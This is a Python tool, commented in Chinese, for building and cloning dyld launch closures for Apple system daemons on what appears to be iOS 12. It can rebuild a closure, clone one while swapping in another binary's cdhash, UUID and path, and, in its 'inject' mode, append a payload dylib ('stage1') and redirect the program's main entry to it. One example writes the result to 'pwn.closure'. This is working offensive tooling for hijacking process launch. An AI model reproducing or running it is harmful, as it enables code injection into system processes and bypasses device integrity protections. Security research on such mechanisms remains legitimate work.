#!/usr/bin/env python3
"""build_closure_v2.py - 组装 / 克隆 dyld-650 launch closure。

三种模式：
  rebuild   从 Mach-O 全量重建（已用 analyticsd 验证：19/19 item 逐字节一致）
  clone     克隆设备上已有的 closure，替换主镜像身份（cdhash/UUID/路径/段）
  inject    rebuild + 追加一个 payload image，并把 MainEntry 指向它

示例
-----
# 1. 自检：重建 analyticsd 的 closure，应与设备上的原版逐字节相同
./tools/build_closure_v2.py selftest

# 2. 从 Mach-O 重建（需要连设备取符号）
./tools/build_closure_v2.py rebuild --target /tmp/keybagd \\
        --path /System/Library/PrivateFrameworks/CoreAnalytics.framework/Support/analyticsd \\
        --out /tmp/keybagd.closure

# 3. 克隆已有 closure 并换主镜像
./tools/build_closure_v2.py clone --ref /tmp/ios12_progclosures.bin --ref-offset 0x1d6184 \\
        --target /tmp/keybagd --path <将替换成的路径> --out /tmp/clone.closure

# 4. 带 payload 注入
./tools/build_closure_v2.py inject --target /tmp/keybagd --path <主路径> \\
        --payload payloads/stage1.dylib --payload-image-num 0x2002 \\
        --entry-offset 0x1000 --out /tmp/pwn.closure --report
"""
import argparse
import json
import os
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, 'lib'))

import closure as C
import closurebuild as B
import dsc
import cache_sym
import fixups
import macho

CACHE_BASE = 0x180000000
PATH_INDEX = os.path.join(HERE, 'lib', 'cache_paths.json')
TRIE_DIR = '/tmp/ios12_tries'
PROGCLOSURES = '/tmp/ios12_progclosures.bin'


# --------------------------------------------------------------------------
def load_reference(blob, offset, path_filter=None):
    """读参考 closure，返回 (LaunchClosure 的 RawItem, {vmOffset: target})。"""
    if not os.path.exists(blob):
        _fetch_progclosures(blob)
    data = open(blob, 'rb').read()
    if offset is None:
        offset = _find_closure(data, path_filter)
    real = C.parse_closure(data, offset)
    imgs = C.image_array_entries(data, real.children[0])
    img = imgs[0][1]
    items = {c.type: c for c in img.children}
    ref_targets = {}
    if 21 in items:
        ref_targets = dict(fixups.decode_binds(items[21].payload))
    init_befores = None
    if 25 in items:
        n = len(items[25].payload) // 4
        init_befores = list(struct.unpack_from('<%dI' % n, items[25].payload, 0))
    ref_cdhash = items[10].payload if 10 in items else None
    return real, ref_targets, data, offset, init_befores, ref_cdhash


def _fetch_progclosures(dest):
    cache = dsc.SharedCache()
    va, size = cache.prog_closures_addr, cache.prog_closures_size
    fo = cache.vm_to_file(va)
    print(f"[*] 拉取 progClosures 段 {size:#x}B @ file {fo:#x} ...")
    with open(dest, 'wb') as f:
        step = 1 << 20
        while size > 0:
            n = min(step, size)
            f.write(cache.reader.read(fo, n))
            fo += n
            size -= n
    print(f"[*] 已保存 {dest}")


def _find_closure(data, needle):
    if not needle:
        raise SystemExit("需要 --ref-offset 或 --path 来定位参考 closure")
    for off, size in C.iter_closures(data):
        it = C.parse_closure(data, off)
        try:
            txt = C.dump_with_images(data, it)
        except Exception:
            continue
        if needle in txt:
            print(f"[*] 参考 closure @ {off:#x} size={size:#x}")
            return off
    raise SystemExit(f"在参考 blob 里找不到包含 {needle!r} 的 closure")


def make_resolver():
    cache = dsc.SharedCache()
    return cache_sym.CacheSymbols(cache, PATH_INDEX, TRIE_DIR).resolve


def dep_numbers(mof):
    paths = json.load(open(PATH_INDEX))
    nums, missing = [], []
    for p in mof.dylibs:
        n = paths.get(p)
        if n is None:
            missing.append(p)
        else:
            nums.append(n + 1)      # closure imageNum = 缓存索引 + 1
    return nums, missing


def build_one(mof, path, image_num=0x2000, resolver=None, ref_targets=None,
              report=False, ref_init_befores=None):
    im = B.make_image(image_num, mof, path, symresolver=resolver,
                      reference_targets=ref_targets)
    deps, missing = dep_numbers(mof)
    im.deps = deps
    # InitBefores = 本镜像之前要跑 initializer 的镜像序列。
    # 这是 dyld 按依赖图排出的 init 顺序，暂时优先从参考 closure 复制；
    # 没有参考时退化成依赖清单本身（多数情况下够用）。
    if ref_init_befores:
        im.init_befores = list(ref_init_befores)
    else:
        im.init_befores = list(deps)
    if report:
        print(f"  镜像 {image_num:#x}  {path}")
        print(f"    cdhash      {mof.cdhash().hex() if mof.cdhash() else '-'}")
        print(f"    uuid        {mof.uuid.hex() if mof.uuid else '-'}")
        print(f"    依赖        {len(deps)} 命中 / {len(mof.dylibs)} 声明"
              + (f"  缺: {missing}" if missing else ""))
        print(f"    rebase      {len(im.rebase_payload)}B")
        print(f"    bind        {len(im.bind_payload)}B"
              f"  未解析 {len(getattr(im, 'unresolved', []))}")
        for u in getattr(im, 'unresolved', [])[:10]:
            print(f"      UNRESOLVED {u}")
    return im


def cmd_selftest(args):
    os.execv(sys.executable, [sys.executable,
                              os.path.join(HERE, 'selftest_closure.py')]
             + ([args.target] if args.target else []))


def cmd_rebuild(args):
    mof = macho.load(args.target)
    resolver = None if args.no_resolve else make_resolver()
    ref = ref_ib = ref_cd = None
    if args.ref:
        _real, ref, _d, _o, ref_ib, ref_cd = load_reference(args.ref, args.ref_offset, args.path)
    same = ref_cd is not None and mof.cdhash() == ref_cd
    im = build_one(mof, args.path, 0x2000, resolver, ref if same else None,
                   report=True, ref_init_befores=ref_ib if same else None)
    if ref is not None and not same:
        print("  [!] 目标与参考 closure 不是同一二进制："
              "InitBefores 用自身依赖近似，bind 不做回填")

    main_entry = _entry_target(im, mof, args)
    blob = B.build_launch_closure(
        [im], top_image_num=0x2000, main_entry=main_entry,
        lib_dyld_entry=_lib_dyld_entry(args),
        libsystem_num=args.libsystem_num,
        closure_flags=args.closure_flags,
        dyld_uuid=b'\0' * 16,
    )
    _write(blob, args.out)
    _report(blob)


def cmd_clone(args):
    real, ref_targets, data, offset, ref_ib, ref_cd = load_reference(
        args.ref, args.ref_offset, args.path)
    mof = macho.load(args.target)
    resolver = None if args.no_resolve else make_resolver()
    im = build_one(mof, args.path, 0x2000, resolver, ref_targets, report=True,
                   ref_init_befores=ref_ib)

    top = {c.type: c for c in real.children if c.type != 2}
    if args.keep_entry:
        main_entry = struct.unpack_from('<Q', top[40].payload)[0]
    else:
        main_entry = _entry_target(im, mof, args)
    blob = B.build_launch_closure(
        [im], top_image_num=0x2000, main_entry=main_entry,
        lib_dyld_entry=struct.unpack_from('<Q', top[37].payload)[0],
        libsystem_num=struct.unpack_from('<I', top[38].payload)[0],
        closure_flags=struct.unpack_from('<I', top[32].payload)[0],
        dyld_uuid=top[33].payload,
    )
    _write(blob, args.out)
    _report(blob)


def cmd_inject(args):
    mof = macho.load(args.target)
    resolver = None if args.no_resolve else make_resolver()
    ref = ref_ib = None
    if args.ref:
        _real, ref, _d, _o, ref_ib, ref_cd = load_reference(args.ref, args.ref_offset, args.path)
    main = build_one(mof, args.path, 0x2000, resolver, ref, report=True,
                     ref_init_befores=ref_ib)

    pmof = macho.load(args.payload)
    # ImageArray 的编号必须连续（firstImageNum + 下标），所以 payload 只能
    # 紧接主镜像。请求别的号时警告并纠正。
    want = int(args.payload_image_num, 0)
    pnum = 0x2001
    if want != pnum:
        print(f"  [!] payload 镜像号必须是 {pnum:#x}（ImageArray 编号连续），"
              f"忽略请求值 {want:#x}")
    payload = build_one(pmof, pmof.install_name or args.payload, pnum,
                        resolver, None, report=True)
    payload.init_befores = []      # 注入镜像不参与 init 顺序表
    if getattr(payload, 'unresolved', []):
        print(f"  [!] payload 有 {len(payload.unresolved)} 个未解析 bind；"
              f"注入用 payload 应当零 fixup")

    # payload 依赖主镜像之外的东西时，声明主镜像为依赖
    main.deps = main.deps + [pnum]

    entry = B.fixups.target_image(pnum, int(args.entry_offset, 0))
    print(f"  MainEntry -> image {pnum:#x} + {int(args.entry_offset, 0):#x}")
    blob = B.build_launch_closure(
        [main, payload], top_image_num=0x2000, main_entry=entry,
        lib_dyld_entry=_lib_dyld_entry(args),
        libsystem_num=args.libsystem_num,
        closure_flags=args.closure_flags,
        dyld_uuid=b'\0' * 16,
    )
    _write(blob, args.out)
    _report(blob)


def _init_befores(real):
    data = None
    imgs = [c for c in real.children if c.type == C.TYPE_IMAGE_ARRAY]
    if not imgs:
        return None
    # InitBefores 挂在 image 上，需要原始字节；从 ImageArray 的 payload 取
    for c in real.children:
        if c.type == C.TYPE_IMAGE_ARRAY:
            for cc in c.children or []:
                for c3 in cc.children or []:
                    if c3.type == 25:
                        n = len(c3.payload) // 4
                        return list(struct.unpack_from('<%dI' % n, c3.payload, 0))
    return None


# --------------------------------------------------------------------------
def _entry_target(im, mof, args):
    """MainEntry = image(0x2000, entryoff)。"""
    off = int(args.entry_offset, 0) if args.entry_offset else (mof.entryoff or 0)
    return fixups.target_image(im.image_num, off)


def _lib_dyld_entry(args):
    if args.lib_dyld_entry:
        return int(args.lib_dyld_entry, 0)
    # 缺省值 = analyticsd closure 里实测的那个（entryVectorForDyld）
    return 0xc4078fa1


def _write(blob, out):
    with open(out, 'wb') as f:
        f.write(blob)
    print(f"[*] 写出 {out}  {len(blob)}B")


def _report(blob):
    """结构自检：重新解析，确认容器完整。"""
    print("\n=== 结构自检 ===")
    ok = True
    try:
        top = C.parse_closure(blob, 0)
    except Exception as e:
        print(f"  解析失败: {e}")
        return
    print(f"  top type={top.type} size={top.size:#x}  "
          f"字节数匹配={len(blob) == 4 + top.size}")
    ok &= len(blob) == 4 + top.size
    arr = [c for c in top.children if c.type == C.TYPE_IMAGE_ARRAY]
    if not arr:
        print("  缺 ImageArray")
        return
    imgs = C.image_array_entries(blob, arr[0])
    print(f"  images={len(imgs)}  " + " ".join(
        f"{num:#x}({len(img.payload)}B payload)" for num, img in imgs))
    for num, img in imgs:
        types = [c.type for c in img.children]
        print(f"    image {num:#x} items: {types}")
    print(f"  校验: {'OK' if ok else 'FAIL'}")


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest='cmd', required=True)

    s = sub.add_parser('selftest', help='重建 analyticsd 的 closure 并与原版逐字节比对')
    s.add_argument('target', nargs='?', default=None)
    s.set_defaults(func=cmd_selftest)

    for name, fn in (('rebuild', cmd_rebuild), ('clone', cmd_clone),
                     ('inject', cmd_inject)):
        p = sub.add_parser(name)
        p.add_argument('--target', required=True, help='主镜像 Mach-O')
        p.add_argument('--path', required=True, help='主镜像在设备上的路径')
        p.add_argument('--out', required=True)
        p.add_argument('--ref', default=PROGCLOSURES, help='参考 closure blob')
        p.add_argument('--ref-offset', default=None,
                       help='参考 closure 在 blob 里的偏移（默认按 --path 搜）')
        p.add_argument('--entry-offset', default=None,
                       help='MainEntry 的 vmOffset（默认用 LC_MAIN entryoff）')
        p.add_argument('--lib-dyld-entry', default=None)
        p.add_argument('--libsystem-num', type=lambda x: int(x, 0), default=1)
        p.add_argument('--closure-flags', type=lambda x: int(x, 0), default=0x2dc)
        p.add_argument('--no-resolve', action='store_true',
                       help='不连设备，只做结构（bind 会为空）')
        p.add_argument('--report', action='store_true')
        if name == 'inject':
            p.add_argument('--payload', required=True, help='要注入的 dylib')
            p.add_argument('--payload-image-num', default='0x2002')
        if name == 'clone':
            p.add_argument('--keep-entry', action='store_true',
                           help='沿用参考 closure 的 MainEntry')
        p.set_defaults(func=fn)

    args = ap.parse_args()
    if getattr(args, 'ref_offset', None):
        args.ref_offset = int(args.ref_offset, 0)
    args.func(args)


if __name__ == '__main__':
    main()
